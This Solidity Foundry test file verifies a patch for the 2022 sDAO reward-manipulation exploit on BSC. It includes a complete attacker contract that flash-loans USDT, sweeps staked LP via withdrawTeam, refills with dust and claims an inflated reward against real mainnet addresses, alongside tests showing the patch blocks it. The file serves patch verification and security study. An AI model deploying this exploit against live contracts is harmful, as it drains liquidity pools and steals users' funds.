// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the sDAO (BSC, Nov 2022) reward-index manipulation.
//
// The fix (patch/fix.diff): withdrawTeam() refuses LPInstance, so the stakers' LP can
// only leave sDAO through unStakeLP(). The contract's LP balance, which
// getPerTokenReward() divides by, can then no longer be swept to zero and refilled
// with dust. The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/sDAO.sol) compiled with the on-chain contract's exact compiler settings;
// it is built by crypto-training's scripts/build-poc-patch.mjs and is the same code the
// EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2022-11-SDAO_exp --match-path test/SDAO_patch.sol -vv

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function approve(address spender, uint256 value) external returns (bool);
    function transfer(address to, uint256 value) external returns (bool);
    function transferFrom(address from, address to, uint256 value) external returns (bool);
}

interface ISDAO is IERC20Min {
    function stakeLP(uint256 _lpAmount) external;
    function unStakeLP(uint256 _lpAmount) external;
    function withdrawTeam(address _token) external;
    function getReward() external;
    function pendingToken(address account) external view returns (uint256);
    function userLPStakeAmount(address account) external view returns (uint256);
    function totalStakeReward() external view returns (uint256);
    function TEAM() external view returns (address);
}

interface IRouter {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;

    function addLiquidity(
        address tokenA,
        address tokenB,
        uint256 amountADesired,
        uint256 amountBDesired,
        uint256 amountAMin,
        uint256 amountBMin,
        address to,
        uint256 deadline
    ) external returns (uint256 amountA, uint256 amountB, uint256 liquidity);
}

interface IDPP {
    function flashLoan(uint256 baseAmount, uint256 quoteAmount, address assetTo, bytes calldata data) external;
}

IERC20Min constant USDT = IERC20Min(0x55d398326f99059fF775485246999027B3197955);
ISDAO constant SDAO = ISDAO(0x6666625Ab26131B490E7015333F97306F05Bf816);
IRouter constant ROUTER = IRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);
IERC20Min constant PAIR = IERC20Min(0x333896437125fF680f146f18c8A164Be831C4C71);
address constant DODO = 0x26d0c625e5F5D6de034495fbDe1F6e9377185618;

/// The DeFiHackLabs attack from test/SDAO_exp.sol (testExploit + DPPFlashLoanCall),
/// moved into its own contract so it can run against both versions. Profit stays here.
contract SDAOAttacker {
    function run() external {
        USDT.approve(address(ROUTER), type(uint256).max);
        SDAO.approve(address(ROUTER), type(uint256).max);
        PAIR.approve(address(ROUTER), type(uint256).max);
        PAIR.approve(address(SDAO), type(uint256).max);
        SDAO.approve(address(this), type(uint256).max);
        IDPP(DODO).flashLoan(0, 500 * 1e18, address(this), new bytes(1));
    }

    function DPPFlashLoanCall(address, uint256, uint256, bytes calldata) external {
        _swap(address(USDT), address(SDAO), 250 * 1e18);
        ROUTER.addLiquidity(
            address(USDT),
            address(SDAO),
            USDT.balanceOf(address(this)),
            SDAO.balanceOf(address(this)) / 2,
            0,
            0,
            address(this),
            block.timestamp + 60
        );
        SDAO.stakeLP(PAIR.balanceOf(address(this)) / 2);
        SDAO.transferFrom(address(this), address(PAIR), SDAO.balanceOf(address(this)));
        SDAO.withdrawTeam(address(PAIR));
        PAIR.transfer(address(SDAO), 13 * 1e15);
        SDAO.getReward();
        _swap(address(SDAO), address(USDT), SDAO.balanceOf(address(this)));
        USDT.transfer(DODO, 500 * 1e18);
    }

    function _swap(address tokenIn, address tokenOut, uint256 amountIn) internal {
        address[] memory path = new address[](2);
        path[0] = tokenIn;
        path[1] = tokenOut;
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            amountIn, 0, path, address(this), block.timestamp + 60
        );
    }
}

contract SDAOPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x6666625ab26131b490e7015333f97306f05bf816.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 23_241_440);
        vm.label(address(SDAO), "sDAO");
        vm.label(address(PAIR), "sDAO/USDT pair");
        vm.label(address(USDT), "USDT");
    }

    function _applyPatch() internal {
        vm.etch(address(SDAO), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: the unpatched sDAO pays out an inflated reward that drains the pool's USDT.
    function test_vulnerable_exploitDrainsPool() public {
        uint256 pairUsdtBefore = USDT.balanceOf(address(PAIR));
        SDAOAttacker attacker = new SDAOAttacker();
        attacker.run();
        uint256 profit = USDT.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker USDT", profit, 18);
        emit log_named_decimal_uint("vulnerable: pair USDT before", pairUsdtBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair USDT after", USDT.balanceOf(address(PAIR)), 18);
        assertGt(profit, 13_000 * 1e18, "vulnerable sDAO should pay out a drain");
    }

    /// The patched contract: the same attack reverts at withdrawTeam(Pair); the pool, the
    /// staked LP and the reward pot are untouched.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairUsdtBefore = USDT.balanceOf(address(PAIR));
        uint256 stakedLpBefore = PAIR.balanceOf(address(SDAO));
        uint256 sdaoPotBefore = SDAO.balanceOf(address(SDAO));
        SDAOAttacker attacker = new SDAOAttacker();

        vm.expectRevert(bytes("sDAO: staked LP cannot be withdrawn"));
        attacker.run();

        emit log_named_decimal_uint("patched: attacker USDT", USDT.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: pair USDT", USDT.balanceOf(address(PAIR)), 18);
        emit log_named_decimal_uint("patched: LP held by sDAO", PAIR.balanceOf(address(SDAO)), 18);
        assertEq(USDT.balanceOf(address(attacker)), 0, "attacker gets no USDT");
        assertEq(USDT.balanceOf(address(PAIR)), pairUsdtBefore, "pool keeps its USDT");
        assertEq(PAIR.balanceOf(address(SDAO)), stakedLpBefore, "staked LP stays in sDAO");
        assertEq(SDAO.balanceOf(address(SDAO)), sdaoPotBefore, "no reward minted out of sDAO");
    }

    /// The patch keeps staking working: an honest staker earns its pro-rata share of the
    /// 7% sell tax, claims it, and unstakes its LP.
    function test_patched_stakeClaimUnstakeStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address seller = makeAddr("seller");
        deal(address(USDT), alice, 1_000 * 1e18);
        deal(address(USDT), seller, 1_000 * 1e18);

        // alice buys SDAO, adds liquidity and stakes all her LP
        vm.startPrank(alice, alice);
        USDT.approve(address(ROUTER), type(uint256).max);
        SDAO.approve(address(ROUTER), type(uint256).max);
        PAIR.approve(address(SDAO), type(uint256).max);
        _swap(address(USDT), address(SDAO), 500 * 1e18, alice);
        ROUTER.addLiquidity(
            address(USDT), address(SDAO), 500 * 1e18, SDAO.balanceOf(alice), 0, 0, alice, block.timestamp
        );
        uint256 lp = PAIR.balanceOf(alice);
        SDAO.stakeLP(lp);
        vm.stopPrank();
        assertEq(SDAO.userLPStakeAmount(alice), lp, "stake recorded");
        uint256 potBefore = SDAO.totalStakeReward(); // stakeLP just snapshotted the pot

        // someone buys and then sells SDAO: 7% of each leg goes to the stakers' reward pot
        vm.startPrank(seller, seller);
        USDT.approve(address(ROUTER), type(uint256).max);
        SDAO.approve(address(ROUTER), type(uint256).max);
        _swap(address(USDT), address(SDAO), 1_000 * 1e18, seller);
        _swap(address(SDAO), address(USDT), SDAO.balanceOf(seller), seller);
        vm.stopPrank();
        uint256 delta = SDAO.totalStakeReward() - potBefore;
        uint256 lpHeld = PAIR.balanceOf(address(SDAO));
        uint256 expected = lp * (delta * 1e18 / lpHeld) / 1e18;
        uint256 pending = SDAO.pendingToken(alice);
        emit log_named_decimal_uint("reward pot added since the stake", delta, 18);
        emit log_named_decimal_uint("alice's share of staked LP (%)", lp * 100e18 / lpHeld, 18);
        emit log_named_decimal_uint("alice pending reward", pending, 18);
        assertGt(delta, 0, "trades feed the pot");
        assertEq(pending, expected, "pro-rata share of the new rewards");

        // claim and unstake
        uint256 sdaoBefore = SDAO.balanceOf(alice);
        vm.startPrank(alice, alice);
        SDAO.getReward();
        SDAO.unStakeLP(lp);
        vm.stopPrank();
        assertEq(SDAO.balanceOf(alice) - sdaoBefore, pending, "reward paid");
        assertEq(PAIR.balanceOf(alice), lp, "LP returned");
        assertEq(SDAO.userLPStakeAmount(alice), 0, "stake cleared");
    }

    /// withdrawTeam() still sends other tokens to TEAM, but never the staked LP.
    function test_patched_withdrawTeamKeepsStakedLp() public {
        _applyPatch();
        address team = SDAO.TEAM();
        deal(address(USDT), address(SDAO), 10 * 1e18);
        uint256 teamBefore = USDT.balanceOf(team);
        SDAO.withdrawTeam(address(USDT));
        assertEq(USDT.balanceOf(team) - teamBefore, 10 * 1e18, "stray USDT swept to TEAM");
        assertEq(USDT.balanceOf(address(SDAO)), 0);

        uint256 stakedLp = PAIR.balanceOf(address(SDAO));
        vm.expectRevert(bytes("sDAO: staked LP cannot be withdrawn"));
        SDAO.withdrawTeam(address(PAIR));
        assertEq(PAIR.balanceOf(address(SDAO)), stakedLp, "staked LP stays");
    }

    function _swap(address tokenIn, address tokenOut, uint256 amountIn, address to) internal {
        address[] memory path = new address[](2);
        path[0] = tokenIn;
        path[1] = tokenOut;
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amountIn, 0, path, to, block.timestamp);
    }
}
